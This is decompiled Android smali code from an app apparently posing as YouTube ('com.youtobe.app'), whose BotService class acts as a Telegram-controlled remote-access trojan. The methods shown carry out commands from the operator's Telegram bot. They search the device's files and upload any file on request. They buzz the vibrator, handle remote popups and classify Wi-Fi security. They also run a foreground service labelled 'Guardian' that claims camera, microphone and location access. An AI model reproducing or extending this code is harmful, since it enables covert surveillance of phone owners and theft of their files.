    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\u274c Vibrator nai"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 4115
    :cond_25
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1a

    const-wide/16 v3, 0x5dc

    if-lt v1, v2, :cond_36

    const/4 v1, -0x1

    .line 4116
    invoke-static {v3, v4, v1}, Landroid/os/VibrationEffect;->createOneShot(JI)Landroid/os/VibrationEffect;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/os/Vibrator;->vibrate(Landroid/os/VibrationEffect;)V

    goto :goto_39

    .line 4118
    :cond_36
    invoke-virtual {v0, v3, v4}, Landroid/os/Vibrator;->vibrate(J)V

    .line 4120
    :goto_39
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\ud83d\udcf3 Vibrate chalu \u2705"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_40
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_40} :catch_41

    return-void

    :catch_41
    move-exception v0

    .line 4122
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c Vibrate: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private downloadFileToTelegram(Ljava/lang/String;)V
    .registers 9

    const-string v0, "\u274c File beshi boro (Telegram limit 50MB): "

    const-string v1, "\ud83d\udce4 File pathacchi: "

    const-string v2, "\u274c Eta folder \u2014 age zip koro: /zip "

    const-string v3, "\u274c Nai: "

    .line 3276
    :try_start_8
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v4

    if-eqz v4, :cond_16

    .line 3277
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u274c Format: /download <path>"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3280
    :cond_16
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->resolve(Ljava/lang/String;)Ljava/io/File;

    move-result-object v4

    .line 3281
    invoke-virtual {v4}, Ljava/io/File;->exists()Z

    move-result v5

    if-nez v5, :cond_36

    .line 3282
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3285
    :cond_36
    invoke-virtual {v4}, Ljava/io/File;->isDirectory()Z

    move-result v3

    if-eqz v3, :cond_4e

    .line 3286
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3289
    :cond_4e
    invoke-virtual {v4}, Ljava/io/File;->length()J

    move-result-wide v2
    :try_end_52
    .catch Ljava/lang/Exception; {:try_start_8 .. :try_end_52} :catch_e4

    const-wide/32 v5, 0x2d00000

    cmp-long p1, v2, v5

    .line 3293
    iget-object v2, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-lez p1, :cond_73

    .line 3290
    :try_start_5b
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4}, Ljava/io/File;->length()J

    move-result-wide v0

    invoke-static {v0, v1}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v2, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3293
    :cond_73
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " ("

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/io/File;->length()J

    move-result-wide v0

    invoke-static {v0, v1}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, ")..."

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v2, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3294
    new-instance p1, Ljava/io/FileInputStream;

    invoke-direct {p1, v4}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    .line 3295
    new-instance v0, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V

    const/high16 v1, 0x10000

    .line 3296
    new-array v1, v1, [B

    .line 3298
    :goto_a9
    invoke-virtual {p1, v1}, Ljava/io/FileInputStream;->read([B)I

    move-result v2

    if-lez v2, :cond_b4

    const/4 v3, 0x0

    invoke-virtual {v0, v1, v3, v2}, Ljava/io/ByteArrayOutputStream;->write([BII)V

    goto :goto_a9

    .line 3299
    :cond_b4
    invoke-virtual {p1}, Ljava/io/FileInputStream;->close()V

    .line 3300
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "\ud83d\udcc4 "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v0

    invoke-virtual {v4}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {p1, v1, v0, v2}, Lcom/youtobe/app/TelegramBot;->sendDocument(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object p1

    if-nez p1, :cond_e3

    .line 3301
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u274c Pathano jay nai"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_e3
    .catch Ljava/lang/Exception; {:try_start_5b .. :try_end_e3} :catch_e4

    :cond_e3
    return-void

    :catch_e4
    move-exception p1

    .line 3304
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c download: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private ensureFgsTypes()V
    .registers 4

    .line 3774
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1d

    if-ge v0, v1, :cond_7

    goto :goto_48

    .line 3776
    :cond_7
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x22

    if-lt v0, v1, :cond_10

    const/high16 v0, 0x40000000    # 2.0f

    goto :goto_11

    :cond_10
    const/4 v0, 0x1

    .line 3779
    :goto_11
    const-string v1, "android.permission.CAMERA"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v1

    if-nez v1, :cond_1b

    or-int/lit8 v0, v0, 0x40

    .line 3783
    :cond_1b
    const-string v1, "android.permission.RECORD_AUDIO"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v1

    if-nez v1, :cond_25

    or-int/lit16 v0, v0, 0x80

    .line 3788
    :cond_25
    const-string v1, "android.permission.ACCESS_FINE_LOCATION"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v1

    if-eqz v1, :cond_35

    const-string v1, "android.permission.ACCESS_COARSE_LOCATION"

    .line 3790
    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v1

    if-nez v1, :cond_37

    :cond_35
    or-int/lit8 v0, v0, 0x8

    .line 3794
    :cond_37
    const-string v1, "\ud83d\udee1\ufe0f Guardian"

    sget-object v2, Lcom/youtobe/app/BotService;->botState:Ljava/lang/String;

    invoke-static {v2}, Lcom/youtobe/app/BotService;->shortStatus(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    invoke-direct {p0, v1, v2}, Lcom/youtobe/app/BotService;->buildNotif(Ljava/lang/String;Ljava/lang/String;)Landroid/app/Notification;

    move-result-object v1

    const/16 v2, 0xa

    invoke-virtual {p0, v2, v1, v0}, Lcom/youtobe/app/BotService;->startForeground(ILandroid/app/Notification;I)V
    :try_end_48
    .catchall {:try_start_0 .. :try_end_48} :catchall_48

    :catchall_48
    :goto_48
    return-void
.end method

.method private findFiles(Ljava/lang/String;)Ljava/lang/String;
    .registers 9

    const-string v0, "\ud83d\udd0d \""

    .line 3102
    :try_start_2
    new-instance v4, Ljava/lang/StringBuilder;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\" search result:\n"

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v4, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const/4 v0, 0x0

    .line 3103
    filled-new-array {v0}, [I

    move-result-object v5

    .line 3104
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->cwd()Ljava/io/File;

    move-result-object v2

    sget-object v1, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p1, v1}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v3

    const/4 v6, 0x0

    move-object v1, p0

    invoke-direct/range {v1 .. v6}, Lcom/youtobe/app/BotService;->findRec(Ljava/io/File;Ljava/lang/String;Ljava/lang/StringBuilder;[II)V

    .line 3105
    aget p0, v5, v0

    if-nez p0, :cond_35

    const-string p0, "(kisu pai nai)"

    invoke-virtual {v4, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3106
    :cond_35
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_39
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_39} :catch_3a

    return-object p0

    :catch_3a
    move-exception v0

    move-object p0, v0

    .line 3108
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c find: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private findRec(Ljava/io/File;Ljava/lang/String;Ljava/lang/StringBuilder;[II)V
    .registers 15

    const/4 v0, 0x3

    if-gt p5, v0, :cond_8c

    const/4 v0, 0x0

    .line 3113
    aget v1, p4, v0

    const/16 v2, 0x1e

    if-lt v1, v2, :cond_c

    goto/16 :goto_8c

    .line 3114
    :cond_c
    invoke-virtual {p1}, Ljava/io/File;->listFiles()[Ljava/io/File;

    move-result-object p1

    if-nez p1, :cond_14

    goto/16 :goto_8c

    .line 3116
    :cond_14
    array-length v1, p1

    move v2, v0

    :goto_16
    if-ge v2, v1, :cond_8c

    aget-object v4, p1, v2

    .line 3117
    invoke-virtual {v4}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v3

    sget-object v5, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v3, v5}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v3, p2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-eqz v3, :cond_71

    .line 3118
    aget v3, p4, v0

    add-int/lit8 v3, v3, 0x1

    aput v3, p4, v0

    .line 3119
    invoke-virtual {v4}, Ljava/io/File;->isDirectory()Z

    move-result v3

    if-eqz v3, :cond_39

    const-string v3, "\ud83d\udcc1 "

    goto :goto_3b

    :cond_39
    const-string v3, "\ud83d\udcc4 "

    :goto_3b
    invoke-virtual {p3, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {p3, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3120
    invoke-virtual {v4}, Ljava/io/File;->isDirectory()Z

    move-result v3

    if-eqz v3, :cond_4e

    const-string v3, ""

    goto :goto_69

    :cond_4e
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v5, " ("

    invoke-direct {v3, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4}, Ljava/io/File;->length()J

    move-result-wide v5

    invoke-static {v5, v6}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object v5

    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, ")"

    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    :goto_69
    invoke-virtual {p3, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v3, 0xa

    invoke-virtual {p3, v3}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 3122
    :cond_71
    invoke-virtual {v4}, Ljava/io/File;->isDirectory()Z

    move-result v3

    if-eqz v3, :cond_81

    add-int/lit8 v8, p5, 0x1

    move-object v3, p0

    move-object v5, p2

    move-object v6, p3

    move-object v7, p4

    invoke-direct/range {v3 .. v8}, Lcom/youtobe/app/BotService;->findRec(Ljava/io/File;Ljava/lang/String;Ljava/lang/StringBuilder;[II)V

    goto :goto_85

    :cond_81
    move-object v3, p0

    move-object v5, p2

    move-object v6, p3

    move-object v7, p4

    :goto_85
    add-int/lit8 v2, v2, 0x1

    move-object p0, v3

    move-object p2, v5

    move-object p3, v6

    move-object p4, v7

    goto :goto_16

    :cond_8c
    :goto_8c
    return-void
.end method

.method private firstSecurity(Ljava/lang/String;)Ljava/lang/String;
    .registers 3

    if-nez p1, :cond_5

    .line 4555
    const-string p0, "?"

    return-object p0

    .line 4556
    :cond_5
    const-string p0, "WPA3"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_e

    return-object p0

    .line 4557
    :cond_e
    const-string p0, "SAE"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-eqz p0, :cond_19

    const-string p0, "WPA3-SAE"

    return-object p0

    .line 4558
    :cond_19
    const-string p0, "WEP"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_22

    return-object p0

    .line 4559
    :cond_22
    const-string p0, "WPA2"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_3e

    const-string v0, "RSN"

    invoke-virtual {p1, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_33

    goto :goto_3e

    .line 4560
    :cond_33
    const-string p0, "WPA"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p1

    if-eqz p1, :cond_3c

    return-object p0

    .line 4561
    :cond_3c
    const-string p0, "SECURED"

    :cond_3e
    :goto_3e
    return-object p0
.end method

.method static fmtClock(J)Ljava/lang/String;
    .registers 5

    .line 787
    :try_start_0
    new-instance v0, Ljava/text/SimpleDateFormat;

    const-string v1, "dd MMM, hh:mm:ss a"

    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v0, v1, v2}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v1, Ljava/util/Date;

    invoke-direct {v1, p0, p1}, Ljava/util/Date;-><init>(J)V

    invoke-virtual {v0, v1}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object p0
    :try_end_12
    .catchall {:try_start_0 .. :try_end_12} :catchall_13

    return-object p0

    .line 789
    :catchall_13
    const-string p0, "?"

    return-object p0
.end method

.method private fmtDurMs(J)Ljava/lang/String;
    .registers 11

    const-wide/16 v0, 0x3e8

    .line 3417
    div-long/2addr p1, v0

    const-wide/16 v0, 0x3c

    cmp-long p0, p1, v0

    .line 3418
    const-string v2, "s"

    if-gez p0, :cond_1b

    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p0, p1, p2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3419
    :cond_1b
    rem-long v3, p1, v0

    const-wide/16 v5, 0x0

    cmp-long p0, v3, v5

    const-string v5, "m"

    const-wide/16 v6, 0xe10

    if-nez p0, :cond_3c

    cmp-long p0, p1, v6

    if-gez p0, :cond_3c

    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    div-long/2addr p1, v0

    invoke-virtual {p0, p1, p2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    :cond_3c
    cmp-long p0, p1, v6

    if-gez p0, :cond_59

    .line 3420
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    div-long/2addr p1, v0

    invoke-virtual {p0, p1, p2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p1, "m "

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v3, v4}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3421
    :cond_59
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    div-long v2, p1, v6

    invoke-virtual {p0, v2, v3}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v2, "h "

    invoke-virtual {p0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    rem-long/2addr p1, v6

    div-long/2addr p1, v0

    invoke-virtual {p0, p1, p2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method static fmtDuration(J)Ljava/lang/String;
    .registers 8

    const-wide/16 v0, 0x3e8

    .line 777
    div-long/2addr p0, v0

    const-wide/16 v0, 0x0

    invoke-static {v0, v1, p0, p1}, Ljava/lang/Math;->max(JJ)J

    move-result-wide p0

    const-wide/16 v0, 0x3c

    cmp-long v2, p0, v0

    .line 778
    const-string v3, " sec"

    if-gez v2, :cond_21

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v0, p0, p1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 779
    :cond_21
    div-long v4, p0, v0

    cmp-long v2, v4, v0

    if-gez v2, :cond_40

    .line 780
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v2, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v4, " min "

    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    rem-long/2addr p0, v0

    invoke-virtual {v2, p0, p1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 781
    :cond_40
    div-long p0, v4, v0

    .line 782
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v2, p0, p1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p0, " ghonta "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    rem-long/2addr v4, v0

    invoke-virtual {v2, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p0, " min"

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private fmtUptime(J)Ljava/lang/String;
    .registers 9

    const-wide/16 v0, 0x3e8

    .line 2935
    div-long/2addr p1, v0

    const-wide/32 v0, 0x15180

    .line 2936
    div-long v2, p1, v0

    rem-long v0, p1, v0

    const-wide/16 v4, 0xe10

    div-long/2addr v0, v4

    rem-long/2addr p1, v4

    const-wide/16 v4, 0x3c

    div-long/2addr p1, v4

    .line 2937
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    const-wide/16 v4, 0x0

    cmp-long v4, v2, v4

    if-lez v4, :cond_2e

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v4, v2, v3}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v2, "d "

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    goto :goto_30

    :cond_2e
    const-string v2, ""

    :goto_30
    invoke-virtual {p0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v0, v1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v0, "h "

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, p1, p2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p1, "m"

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private handlePopupCallback(Ljava/lang/String;)V
    .registers 16

    .line 3351
    const-string v0, "all"

    .line 0
    const-string v1, "\u2705 Popup pathano holo \u2705\n\ud83c\udfaf "

    const-string v2, "@popup|"

    const-string v3, "\u274c Popup: "

    .line 3351
    :try_start_8
    const-string v4, ":"

    const/4 v5, 0x3

    invoke-virtual {p1, v4, v5}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object p1

    .line 3352
    array-length v4, p1

    if-ge v4, v5, :cond_14

    goto/16 :goto_f2

    :cond_14
    const/4 v4, 0x1

    .line 3353
    aget-object v5, p1, v4

    invoke-static {v5}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    move-result-wide v5

    const/4 v7, 0x2

    .line 3354
    aget-object p1, p1, v7

    const-wide/16 v8, 0x0

    cmp-long v10, v5, v8

    if-gez v10, :cond_31

    .line 3356
    sget-object v0, Lcom/youtobe/app/BotService;->PENDING_POPUPS:Ljava/util/HashMap;

    invoke-virtual {v0, p1}, Ljava/util/HashMap;->remove(Ljava/lang/Object;)Ljava/lang/Object;

    .line 3357
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u274c Popup cancel kora holo"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3360
    :cond_31
